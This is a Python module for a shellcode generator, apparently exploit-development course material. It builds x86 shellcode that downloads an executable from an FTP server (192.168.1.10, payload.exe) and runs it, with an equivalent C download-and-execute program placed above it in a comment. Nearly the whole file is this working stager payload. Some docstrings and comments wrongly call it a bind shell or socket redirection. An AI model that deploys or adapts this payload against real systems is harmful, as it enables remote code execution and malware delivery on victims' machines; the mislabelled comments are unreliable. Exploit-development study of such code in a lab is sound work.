"""Bring-your-own-shellcode example for ``shellcoder-v2.py --custom``.

This wrapper demonstrates the custom-module contract while reusing the
educational bind-shell builder as a starting point for further changes.
"""

'''
If FtpGetFileA fails, check:
- InternetConnectA returned non-NULL.
- INTERNET_FLAG_PASSIVE is set (active FTP often fails behind NAT).
- Username/password are correct.
- Remote path is relative to the FTP root (e.g., payload.exe, not /tmp/ftp/payload.exe).
- FTP_TRANSFER_TYPE_BINARY is set.

#include <windows.h>
#include <wininet.h>
#include <stdio.h>
#include <string.h>

#ifdef _MSC_VER
#pragma comment(lib, "wininet.lib")
#endif

/* Change these to match your lab */
#define FTP_SERVER      "192.168.1.10"
#define FTP_PORT        21
#define FTP_USER        "user"
#define FTP_PASS        "pass"
#define FTP_REMOTE_FILE "payload.exe"

int main(void)
{
    HINTERNET hInternet = NULL;
    HINTERNET hFtp = NULL;
    char tempPath[MAX_PATH];
    char localFile[MAX_PATH];
    BOOL ok;

    /* Build a safe local path: %TEMP%\p.exe */
    GetTempPathA(MAX_PATH, tempPath);
    strcpy(localFile, tempPath);
    strcat(localFile, "p.exe");

    /* 1. Initialize WinINet */
    hInternet = InternetOpenA(
        "OSED-FTP",                 /* User-Agent */
        INTERNET_OPEN_TYPE_DIRECT,  /* Direct connection */
        NULL,                       /* No proxy */
        NULL,                       /* No proxy bypass */
        0                           /* Flags */
    );
    if (hInternet == NULL) {
        printf("InternetOpenA failed: %lu\n", GetLastError());
        return 1;
    }

    /* 2. Connect to the FTP server */
    hFtp = InternetConnectA(
        hInternet,
        FTP_SERVER,
        FTP_PORT,
        FTP_USER,
        FTP_PASS,
        INTERNET_SERVICE_FTP,       /* FTP service */
        INTERNET_FLAG_PASSIVE,      /* Passive mode */
        0                           /* Context */
    );
    if (hFtp == NULL) {
        printf("InternetConnectA failed: %lu\n", GetLastError());
        InternetCloseHandle(hInternet);
        return 1;
    }

    /* 3. Download the remote file */
    ok = FtpGetFileA(
        hFtp,
        FTP_REMOTE_FILE,            /* Remote path, relative to FTP root */
        localFile,                  /* Local destination */
        FALSE,                      /* Overwrite if exists */
        FILE_ATTRIBUTE_NORMAL,
        FTP_TRANSFER_TYPE_BINARY,   /* Binary transfer */
        0                           /* Context */
    );

    if (!ok) {
        DWORD err = GetLastError();
        char resp[1024] = {0};
        DWORD respLen = sizeof(resp);

        InternetGetLastResponseInfoA(&err, resp, &respLen);
        printf("FtpGetFileA failed: %lu (%s)\n", err, resp);

        InternetCloseHandle(hFtp);
        InternetCloseHandle(hInternet);
        return 1;
    }

    /* 4. Close handles */
    InternetCloseHandle(hFtp);
    InternetCloseHandle(hInternet);

    printf("Downloaded to %s\n", localFile);

    /* 5. Execute the downloaded file */
    if (WinExec(localFile, SW_SHOWNORMAL) <= 31) {
        printf("WinExec failed: %lu\n", GetLastError());
        return 1;
    }

    return 0;
}
'''

from shellcode.payload_utils import (
  flatten_asm,
  format_shellcode_asm,
)
from shellcode.push_string import push_string
from shellcode.shellcode_helper import ShellcodeHelper

def ftp_internet_shellcode(username, password, ip, remote_url, local_file_path, bad_bytes=None):
  """Return bind-shell assembly using the standard custom-module signature.

  """
  var = ShellcodeHelper(bad_bytes=bad_bytes)

  # Add functions
  f_term_process = "TerminateProcess" # kernel32.dll
  f_create_process = "CreateProcessA"  # kernel32.dll

  f_internet_open = "InternetOpenA" # wininet.dll
  f_internet_connecta = "InternetConnectA" # wininet.dll
  f_ftp_get_filea = "FtpGetFileA" # wininet.dll
  f_close_internet_handle = "InternetCloseHandle" # wininet.dll

  v_startup_info = "lpStartupInfo"
  v_proc_info = "lpProcessInformation"

  var.add(v_proc_info, reserve=0x20)
  var.add(v_startup_info, reserve=0x44)

  for function_name in (
        f_internet_open,
        f_internet_connecta,
        f_term_process,
        f_create_process,
        f_close_internet_handle,
        f_ftp_get_filea
    ):
        var.add(function_name)

  # Add variables as needed
  v_internet_open_agent = "user_agent"

  v_ip_address = "ip_address"
  v_username = "username"
  v_password = "password"

  v_internet_open_handle = "inet_handle"
  v_internet_connecta_handle = "inet_connecta_handle"
  v_file_handle = "file_handle"

  v_remote_url = "remote_url"
  v_local_file_path = "local_file_path"

  var.add(v_remote_url)
  var.add(v_ip_address)
  var.add(v_username)
  var.add(v_password)

  var.add(v_local_file_path)
  var.add(v_file_handle)
  var.add(v_internet_open_agent)
  var.add(v_internet_open_handle)
  var.add(v_internet_connecta_handle)

  asm = [
    "start:",
    var.get_esp_setup()                    , # reserve scratch space for variables and temporary structures
    var.get_clear_variables()              , # zero the stack-backed variable area
    var.get_common_shellcode()             , # locate kernel32 and bootstrap resolver helpers

    "   resolve_symbols_kernel32: ",  # resolve APIs exported directly by kernel32
    var.find_function(f_term_process),
    var.find_function(f_create_process),

    "   load_wininet:                         ",  # load winsock before resolving socket APIs
    var.load_library("wininet.dll"),

    "   resolve_symbols_wininet:         ",
    var.find_function(f_internet_open),
    var.find_function(f_internet_connecta),
    var.find_function(f_ftp_get_filea),
    var.find_function(f_close_internet_handle),

    "   create_user_agent:               ",
    push_string("Mozilla User Agent ...", target_reg="esi"),
    var.write_var(v_internet_open_agent, reg_src="esi"),

    "   call_internet_open:              ",
    "   xor eax, eax                     ",
    "   push eax                         ",
    "   push eax                         ",
    "   push eax                         ",
    "   inc eax                          ",
    "   push eax                         ",
    var.push_var_value(v_internet_open_agent, "ebx"),
    var.call_function(f_internet_open),
    var.write_var(v_internet_open_handle),

    "   create_remote_strings:           ",
    push_string(ip, target_reg="esi"),
    var.write_var(v_ip_address, reg_src="esi"),

    push_string(remote_url, target_reg="esi"),
    var.write_var(v_remote_url, reg_src="esi"),

    push_string(username, target_reg="esi"),
    var.write_var(v_username, reg_src="esi"),

    push_string(password, target_reg="esi"),
    var.write_var(v_password, reg_src="esi"),

    # InternetConnectA(hInternet, "192.168.1.10", 21, "user", "pass", INTERNET_SERVICE_FTP, INTERNET_FLAG_PASSIVE, 0)
    "   call_internet_connecta:          ",
    "   xor eax, eax                     ",
    "   push eax                         ",
    "   mov al, 0x8                       ",
    "   shl eax, 0x18                    ", # EAX = 0x08000000 = INTERNET_FLAG_PASSIVE
    "   push eax                         ",
    "   xor eax, eax                     ",
    "   inc eax                          ",
    "   push eax                         ", # INTERNET_SERVICE_FTP = 1
    var.push_var_value(v_password),
    var.push_var_value(v_username),
    "   xor eax, eax                     ",
    "   mov al, 0x15                     ",  # FTP port 21 = 0x15
    "   push eax                         ",
    var.push_var_value(v_ip_address),
    var.push_var_value(v_internet_open_handle),
    var.call_function(f_internet_connecta),
    var.write_var(v_internet_connecta_handle),

    # FtpGetFileA(hFtp, "payload.exe", "C:\Temp\p.exe", FALSE, FILE_ATTRIBUTE_NORMAL, FTP_TRANSFER_TYPE_BINARY, 0)
    "   create_local_file_path:               ",
    push_string(local_file_path, target_reg="esi"),
    var.write_var(v_local_file_path, reg_src="esi"),

    "   call_ftp_get_filea:              ",
    "   xor eax, eax                     ",
    "   push eax                         ",
    "   inc eax                          ",
    "   inc eax                          ",        # FTP_TRANSFER_TYPE_BINARY = 2
    "   push eax                         ",
    "   mov al, 0x80                     ",        # FILE_ATTRIBUTE_NORMAL = 0x80
    "   push eax                         ",
    "   xor eax, eax                     ",
    "   push eax                         ",
    var.push_var_value(v_local_file_path),
    var.push_var_value(v_remote_url),
    var.push_var_value(v_internet_connecta_handle),
    var.call_function(f_ftp_get_filea),

    "   call_internet_close_handle:      ",
    var.push_var_value(v_internet_connecta_handle),
    var.call_function(f_close_internet_handle),

    var.push_var_value(v_internet_open_handle),
    var.call_function(f_close_internet_handle),

    "   create_startupinfoa:                 ",  # set cb and STARTF_USESTDHANDLES in STARTUPINFOA
    "       xor eax, eax                    ;",
    "       mov al, 0x44                    ;",
    var.write_var(v_startup_info, "eax", 0x00),  # offset 0x00: cb = sizeof(STARTUPINFOA)
    "       add al, 0xBB                    ;",  # eax = 0xFF
    "       inc eax                         ;",  # eax = 0x100
    var.write_var(v_startup_info, "eax", 0x2C),  # offset 0x2C: dwFlags = 0x100

    "   call_createprocessa:                 ",  # spawn cmd.exe with inherited stdio redirected to the socket
    var.push_var_address(v_proc_info),  # lpProcessInformation = ptr to v_proc_info
    var.push_var_address(v_startup_info),  # lpStartupInfo = ptr to v_startup_info
    "       xor eax, eax                    ;",
    "       push eax                        ;",  # lpCurrentDirectory = NULL
    "       push eax                        ;",  # lpEnvironment = NULL
    "       push eax                        ;",  # dwCreationFlags = NULL
    "       inc eax                         ;",  #
    "       push eax                        ;",  # bInheritHandles = TRUE
    "       dec eax                         ;",  #
    "       push eax                        ;",  # lpThreadAttributes = NULL
    "       push eax                        ;",  # lpProcessAttributes = NULL
    var.push_var_value(v_local_file_path, "ebx"),
    "       push eax                        ;",  # lpApplicationName = NULL
    var.call_function(f_create_process),

    "   exec_shellcode:                   ",  # terminate the original thread/process context after the child is created
        "       xor ecx, ecx             ;",
        "       push ecx                 ;",
        "       push 0xffffffff          ;",
        var.call_function(f_term_process),
  ]
  return format_shellcode_asm("\n".join(flatten_asm(asm)))
